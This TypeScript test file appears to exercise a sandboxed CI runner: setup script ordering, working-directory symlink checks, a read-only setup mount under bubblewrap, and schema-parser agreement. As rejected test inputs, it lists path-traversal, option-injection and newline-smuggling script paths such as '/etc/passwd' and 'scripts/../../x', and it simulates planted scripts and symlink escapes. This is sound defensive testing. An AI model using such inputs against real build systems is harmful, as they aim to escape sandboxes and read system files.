  assert.equal(materializeSetup(r.git, r.base, ['scripts/setup.sh'], empty).length, 1);
  assert.throws(() => materializeSetup(r.git, r.base, ['scripts/setup.sh', 'scripts/setup.sh'], join(TMP, 'mat-dest-dup')), /more than once/);
  assert.throws(() => materializeSetup(r.git, r.base, ['scripts/setup.sh'], 'relative/out'), /absolute/);
  assert.deepEqual(materializeSetup(r.git, r.base, [], join(TMP, 'mat-dest-none')), []);
});

// ---- running setup, and the directory check before every command ------------------------------------------------------------

type Call = { step: string; command: string; cwd: string; script?: string };
function recording(exits: Record<string, number> = {}, fail?: (c: Call) => boolean): { runner: SandboxRunner; calls: Call[] } {
  const calls: Call[] = [];
  const runner: SandboxRunner = async (input) => {
    calls.push(input);
    return { exitCode: fail?.(input) ? 9 : (exits[input.step] ?? 0), durationMs: 3 };
  };
  return { runner, calls };
}
const withSetup = (setup: string[], more: Partial<Environment> = {}): Environment => ({ ...normalizeEnvironment(v2({ commands: { install: 'npm ci', typecheck: 'npm run typecheck', lint: 'npm run lint', test: 'npm test' } })), setup, ...more });

test('setup scripts run first, in order, under the install step, with the configured directory', async () => {
  const a = recording();
  const env = withSetup(['scripts/a.sh', 'b.sh'], { workingDirectory: 'app' });
  const results = await runEnvironment(env, 'install', a.runner, undefined, { setupAvailable: true });
  assert.deepEqual(results.map((r) => `${r.step}:${r.status}`), ['Install:passed']);
  assert.deepEqual(a.calls.map((c) => [c.step, c.script ?? c.command, c.cwd]), [['Install', 'scripts/a.sh', 'app'], ['Install', 'b.sh', 'app'], ['Install', 'npm ci', 'app']]);
  // A failing script is a failed install: nothing after it runs.
  const b = recording({}, (c) => c.script === 'scripts/a.sh');
  const failed = await runEnvironment(env, 'install', b.runner, undefined, { setupAvailable: true });
  assert.deepEqual(failed.map((r) => [r.step, r.status, r.exitCode]), [['Install', 'failed', 9]]);
  assert.equal(b.calls.length, 1);
  // With no install command, the scripts are the install.
  const c = recording();
  assert.deepEqual((await runEnvironment(withSetup(['a.sh'], { commands: { install: null, test: 't', lint: null, typecheck: null, testFile: null } }), 'install', c.runner, undefined, { setupAvailable: true })).map((r) => r.status), ['passed']);
  // The checks never run setup.
  const d = recording();
  await runEnvironment(env, 'checks', d.runner, undefined, { setupAvailable: true });
  assert.deepEqual(d.calls.map((x) => x.script), [undefined, undefined, undefined]);
});

test('setup that cannot be run from the protected copy fails the install without running anything', async () => {
  const a = recording();
  const results = await runEnvironment(withSetup(['a.sh']), 'install', a.runner);
  assert.deepEqual(results.map((r) => [r.step, r.status]), [['Install', 'failed']]);
  assert.equal(a.calls.length, 0);
  // A legacy environment's setup commands are not run by this release, and no script is ever started for them.
  const legacy = recording();
  await runEnvironment({ ...withSetup(['make deps']), legacy: true }, 'install', legacy.runner);
  assert.deepEqual(legacy.calls.map((c) => c.script), [undefined]);
});

test('the working directory is checked immediately before each command, and a failed check fails that step', async () => {
  const seen: string[] = [];
  const a = recording();
  const env = withSetup(['a.sh'], { workingDirectory: 'app' });
  await runEnvironment(env, 'install', a.runner, undefined, { setupAvailable: true, beforeCommand: (cwd) => void seen.push(`${cwd}@${a.calls.length}`) });
  assert.deepEqual(seen, ['app@0', 'app@1'], 'once per command, before it starts');
  // The directory is replaced by a link between two commands: the second never starts.
  let swapped = false;
  const b: Call[] = [];
  const runner: SandboxRunner = async (input) => {
    b.push(input);
    swapped = true;
    return { exitCode: 0, durationMs: 1 };
  };
  const results = await runEnvironment(env, 'install', runner, undefined, {
    setupAvailable: true,
    beforeCommand: () => {
      if (swapped) throw new ConfigError('the working directory is now a link');
    },
  });
  assert.deepEqual(results.map((r) => [r.status, r.exitCode]), [['failed', null]]);
  assert.equal(b.length, 1);
  const checks: string[] = [];
  const c = recording();
  await runEnvironment(env, 'checks', c.runner, undefined, { beforeCommand: (cwd) => void checks.push(cwd) });
  assert.deepEqual(checks, ['app', 'app', 'app']);
});

// ---- prepare releases a version-2 environment to every stage ------------------------------------------------------------------

const SHA = (c: string) => c.repeat(40);
const state: FactoryState = { stage: 'building', since: '2026-11-09T11:00:00Z', round: 1, attempts: 0, runs: [], pr: 51, gatedSha: SHA('a'), attempt: 'mhs1abc' };
const prepared = { attempt: 'mhs1abc', defaultBranch: 'main', baseSha: SHA('b'), branchSha: SHA('a'), state };

test('prepare releases a monorepo directory, setup scripts and a pinned package manager to every stage, which now install all of it', () => {
  const inDir = v2({ workingDirectory: 'app' });
  const withScripts = v2({ setup: ['setup.sh'] });
  const pinned = v2({ runtimes: { node: '24.x' }, packageManager: { name: 'npm', version: '10.9.2' } });
  for (const workflow of ['plan', 'build', 'verify', 'review', 'fix'] as const) {
    const st = { ...state, stage: ({ plan: 'planning', build: 'building', verify: 'ci', review: 'in-review', fix: 'fixing' } as const)[workflow] };
    for (const [what, c] of [['directory', inDir], ['setup', withScripts], ['package manager', pinned]] as const) {
      const o = outputs({ ...prepared, workflow, state: st }, c);
      // The whole environment travels as one value and its digest, which every job that runs a command re-checks.
      assert.deepEqual(parseEnvironment(o.environment ?? ''), normalizeEnvironment(c), `${workflow} ${what}`);
      assert.equal(o['environment-digest'], environmentDigest(normalizeEnvironment(c)), `${workflow} ${what}`);
    }
  }
});

// ---- scripts/run-environment.ts and scripts/sandboxed.sh ---------------------------------------------------------------------

function world(name: string) {
  const dir = join(TMP, name);
  const workspace = join(dir, 'workspace');
  const temp = join(dir, 'temp');
  mkdirSync(join(workspace, 'app'), { recursive: true });
  mkdirSync(temp);
  const log = join(dir, 'argv.log');
  const sandbox = join(dir, 'sandbox.sh');
  writeFileSync(sandbox, `#!/usr/bin/env bash\nset -eu\nprintf '%s\\0' "$@" >> "${log}"\nprintf '\\n' >> "${log}"\nif [ "$1" = "--setup" ]; then cd "$GITHUB_WORKSPACE/\${3:-.}"; exec bash --noprofile --norc "$RUNNER_TEMP/${SETUP_DIRECTORY}/$2"; fi\ncd "$GITHUB_WORKSPACE/\${2:-.}"\nexec bash -c "$1"\n`);
  chmodSync(sandbox, 0o755);
  return { dir, workspace, temp, log, sandbox };
}
function run(w: ReturnType<typeof world>, step: string, environment: Environment, extra: Record<string, string> = {}) {
  return spawnSync(process.execPath, ['--no-warnings', join(ROOT, 'scripts/run-environment.ts'), step], {
    env: { PATH: process.env.PATH, GITHUB_WORKSPACE: w.workspace, RUNNER_TEMP: w.temp, FACTORY_SANDBOX: w.sandbox, ENVIRONMENT: JSON.stringify(environment), ENVIRONMENT_DIGEST: environmentDigest(environment), ...extra },
    encoding: 'utf8',
  });
}
const cmd = (c: Partial<Environment['commands']>, more: Partial<Environment> = {}): Environment => ({ ...normalizeEnvironment(v2({})), commands: { install: null, test: 'true', lint: null, typecheck: null, testFile: null, ...c }, ...more });

test('run-environment runs in a configured directory, and refuses one that is, or has become, a link', () => {
  const w = world('run-dir');
  const ok = run(w, 'test', cmd({ test: 'pwd > where' }, { workingDirectory: 'app' }));
  assert.equal(ok.status, 0, ok.stderr);
  assert.equal(existsSync(join(w.workspace, 'app', 'where')), true);
  rmSync(join(w.workspace, 'app'), { recursive: true });
  mkdirSync(join(w.dir, 'elsewhere'));
  symlinkSync(join(w.dir, 'elsewhere'), join(w.workspace, 'app'));
  const linked = run(w, 'test', cmd({ test: 'touch escaped' }, { workingDirectory: 'app' }));
  assert.notEqual(linked.status, 0);
  assert.equal(existsSync(join(w.dir, 'elsewhere', 'escaped')), false);
  // A link that stays inside the workspace is refused as well: no component may be a link.
  const w2 = world('run-dir-inside');
  mkdirSync(join(w2.workspace, 'real'));
  symlinkSync(join(w2.workspace, 'real'), join(w2.workspace, 'alias'));
  assert.notEqual(run(w2, 'test', cmd({ test: 'touch ran' }, { workingDirectory: 'alias' })).status, 0);
  assert.equal(existsSync(join(w2.workspace, 'real', 'ran')), false);
  assert.equal(existsSync(w2.log), false, 'the sandbox was never started');
});

test('run-environment runs setup only from the protected copy it makes itself, and refuses without a baseline to make it from', () => {
  const w = world('run-setup');
  const env = cmd({ install: 'echo installed >> order' }, { setup: ['scripts/prep.sh'] });
  // A copy that someone left in the temp directory is not a copy: with no baseline commit to copy from, nothing runs, whatever is there.
  mkdirSync(join(w.temp, SETUP_DIRECTORY, 'scripts'), { recursive: true });
  writeFileSync(join(w.temp, SETUP_DIRECTORY, 'scripts', 'prep.sh'), 'echo planted >> order\n');
  const none = run(w, 'install', env);
  assert.equal(none.status, 2, none.stderr);
  assert.match(none.stderr, /BASELINE_SHA/);
  assert.equal(existsSync(w.log), false);
  assert.equal(existsSync(join(w.workspace, 'order')), false);
  // The other steps do not need the copy, and the environment of a repository with no setup scripts does not need a baseline.
  assert.equal(run(world('run-setup-test'), 'test', env).status, 0);
  assert.equal(run(world('run-setup-none'), 'install', cmd({ install: 'true' })).status, 0);
});

test('run-environment refuses a step whose package manager is not the pinned one, before anything runs', () => {
  const w = world('run-pm');
  const env = cmd({}, { runtimes: { node: '24.x', python: null }, packageManager: { name: 'npm', version: '0.0.1' } });
  const r = run(w, 'test', env);
  assert.equal(r.status, 2);
  assert.match(r.stderr, /not the configured 0\.0\.1/);
  assert.equal(existsSync(w.log), false);
});

function sandboxScript(name: string) {
  const dir = join(TMP, name);
  const bin = join(dir, 'bin');
  const workspace = join(dir, 'ws');
  const temp = join(dir, 'temp');
  mkdirSync(bin, { recursive: true });
  mkdirSync(join(workspace, 'packages', 'app'), { recursive: true });
  mkdirSync(temp);
  writeFileSync(join(bin, 'bwrap'), '#!/bin/sh\nfor a in "$@"; do printf \'%s\\n\' "$a"; done\n');
  chmodSync(join(bin, 'bwrap'), 0o755);
  const call = (...args: string[]) => spawnSync('bash', [join(ROOT, 'scripts/sandboxed.sh'), ...args], { env: { PATH: `${bin}:${process.env.PATH}`, HOME: join(dir, 'home'), GITHUB_WORKSPACE: workspace, RUNNER_TEMP: temp }, encoding: 'utf8' });
  return { call, workspace, temp, dir };
}

test('sandboxed.sh refuses a working directory with a link in any component, even one that stays inside', () => {
  const s = sandboxScript('sb-links');
  mkdirSync(join(s.workspace, 'real', 'nested'), { recursive: true });
  symlinkSync(join(s.workspace, 'real'), join(s.workspace, 'alias'));
  assert.equal(s.call('npm test', 'packages/app').status, 0);
  for (const dir of ['alias', 'alias/nested']) {
    const r = s.call('npm test', dir);
    assert.notEqual(r.status, 0, dir);
    assert.match(r.stderr, /link/);
    assert.equal(r.stdout, '', `${dir}: bubblewrap was never started`);
  }
});

test('sandboxed.sh runs a setup script from a read-only mount that is outside the workspace and unchangeable by it', () => {
  const s = sandboxScript('sb-setup');
  const mount = join(s.temp, SETUP_DIRECTORY);
  mkdirSync(join(mount, 'scripts'), { recursive: true });
  writeFileSync(join(mount, 'scripts', 'prep.sh'), 'true\n');
  const r = s.call('--setup', 'scripts/prep.sh', 'packages/app');
  assert.equal(r.status, 0, r.stderr);
  const argv = r.stdout.split('\n');
  const at = argv.indexOf('--ro-bind', argv.indexOf('--bind') > -1 ? argv.lastIndexOf('--bind') : 0);
  assert.equal(argv[at + 1], mount);
  assert.equal(argv[at + 2], mount, 'the same fixed path inside and out');
  const tmpfs = argv.findIndex((a, i) => a === '--tmpfs' && argv[i + 1] === s.temp);
  assert.ok(tmpfs > -1 && at > tmpfs, 'the mount goes on after the runner temp directory is hidden');
  const workspaceBind = argv.findIndex((a, i) => a === '--bind' && argv[i + 1] === s.workspace);
  assert.ok(at > workspaceBind, 'and after the workspace, so nothing the workspace holds can sit over it');
  assert.equal(argv[argv.indexOf('--chdir') + 1], join(s.workspace, 'packages', 'app'));
  assert.deepEqual(argv.slice(-5, -1), ['bash', '--noprofile', '--norc', join(mount, 'scripts', 'prep.sh')]);
  // An ordinary command never sees the mount.
  assert.equal(s.call('npm test').stdout.includes(mount), false);
  // Refused: a missing copy, a link in place of it, and any script path that is not a plain relative path inside it.
  for (const bad of ['scripts/absent.sh', '/etc/passwd', '../x', 'scripts/../../x', '-x', 'scripts\nprep.sh', '', 'scripts/']) {
    const x = s.call('--setup', bad);
    assert.notEqual(x.status, 0, JSON.stringify(bad));
    assert.equal(x.stdout, '', JSON.stringify(bad));
  }
  symlinkSync(join(mount, 'scripts', 'prep.sh'), join(mount, 'scripts', 'alias.sh'));
  assert.notEqual(s.call('--setup', 'scripts/alias.sh').status, 0, 'a link inside the copy');
  const none = sandboxScript('sb-setup-none');
  assert.notEqual(none.call('--setup', 'scripts/prep.sh').status, 0, 'no copy at all');
  assert.equal(none.call('--setup', 'scripts/prep.sh').stdout, '');
  const linked = sandboxScript('sb-setup-link');
  mkdirSync(join(linked.dir, 'planted'));
  symlinkSync(join(linked.dir, 'planted'), join(linked.temp, SETUP_DIRECTORY));
  assert.notEqual(linked.call('--setup', 'scripts/prep.sh').status, 0, 'a link in place of the copy');
  assert.equal(s.call('--setup').status, 2);
  assert.equal(s.call('--setup', 'a', 'b', 'c').status, 2);
});

// ---- the schema and the parser are one contract ------------------------------------------------------------------------------

const schema = JSON.parse(readFileSync(new URL('../schemas/factory-v2.schema.json', import.meta.url), 'utf8')) as Record<string, unknown> & { properties: Record<string, Record<string, unknown>>; required: string[] };
const accepted = (value: unknown) => {
  try {
    parseRepoConfig(value);
    return true;
  } catch (err) {
    if (err instanceof ConfigError) return false;
    throw err;
  }
};

test('the schema is version 2 only, closed, and says which rules only the parser can enforce', () => {
  assert.equal(schema.additionalProperties, false);
  assert.deepEqual(schema.properties.version, { const: 2, description: schema.properties.version?.description });
  assert.deepEqual([...schema.required].sort(), ['environment', 'roles', 'version']);
  assert.equal('toolchain' in schema.properties || 'commands' in schema.properties, false, 'the version-1 fields are not in it');
  assert.match(String(schema.description), /parser|router\/repo-config\.ts/);
  const env = schema.properties.environment as { properties: Record<string, Record<string, unknown>>; required: string[]; additionalProperties: unknown };
  assert.deepEqual(Object.keys(env.properties).sort(), ['commands', 'dependencyPolicy', 'packageManager', 'runner', 'runtimes', 'setup', 'workingDirectory']);
  assert.deepEqual((env.properties.runner as { enum: string[] }).enum, [...RUNNERS], 'one list of runners');
  assert.equal(env.additionalProperties, false);
  assert.deepEqual(env.required, ['commands']);
  const pm = env.properties.packageManager as { properties: { version: { pattern: string } } };
  assert.equal(pm.properties.version.pattern, PACKAGE_MANAGER_VERSION.source, 'one exact-version rule');
  assert.deepEqual((env.properties.dependencyPolicy as { enum: string[] }).enum, ['unchanged']);
});

test('the schema and the parser agree on every shared fixture', () => {
  for (const [name, value] of VALID) {
    assert.equal(accepted(value), true, `parser: ${name}`);
    assert.deepEqual(check(schema, value), [], `schema: ${name}`);
  }
  for (const f of INVALID) {
    assert.equal(accepted(f.value), false, `parser: ${f.name}`);
    const problems = check(schema, f.value);
    if (f.runtimeOnly) assert.deepEqual(problems, [], `schema (it cannot express: ${f.runtimeOnly}): ${f.name}`);
    else assert.notDeepEqual(problems, [], `schema: ${f.name}`);
  }
});

test('the schema checker refuses keywords it does not implement', () => {
  assert.throws(() => check({ anyOf: [] }, 1), /does not implement the keyword "anyOf"/);
});
